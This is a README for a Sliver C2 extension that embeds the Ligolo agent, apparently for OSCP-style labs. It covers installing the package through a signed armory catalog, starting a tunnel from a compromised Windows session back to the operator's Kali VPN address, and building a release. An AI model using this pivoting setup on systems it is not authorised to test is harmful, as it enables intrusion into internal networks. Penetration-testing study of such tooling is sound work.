# Ligolo Sliver extension

This repository contains the Windows x64 Ligolo extension. The separate [OSCP Armory catalog](https://github.com/dimasma0305/oscp-armory) lists this repository and its signing key. Sliver downloads the signed package from this repository's latest release.

## Install

Register the catalog once, then install this package:

```text
armory add oscp-armory --url https://api.github.com/repos/dimasma0305/oscp-armory/releases --pubkey RWScyfG+p3nRK8aErzfiRibvvPZxxWkW694BVKpXQQJ5CelCfJKEZPXg
armory install ligolo-start --armory oscp-armory
```

Select a Windows x64 session and supply your current Kali VPN address:

```text
use <SESSION_ID>
ligolo-start <KALI_VPN_IP>:11601
ligolo-status
ligolo-stop
```

Run the Ligolo proxy and manage its tunnels separately on Kali.

## Build a release

On Kali with MinGW and Minisign installed:

```sh
python3 build_extension.py --agent /path/to/windows/agent.exe
```

Upload `dist/ligolo-start.tar.gz` and `dist/ligolo-start.minisig` as assets on a tagged release. The signing key stays at `~/.config/oscp-ligolo-armory/minisign.key` outside this repository. The catalog pins the corresponding public key. The package embeds the Ligolo agent, so installation needs no local `agent.exe` or HTTP server.
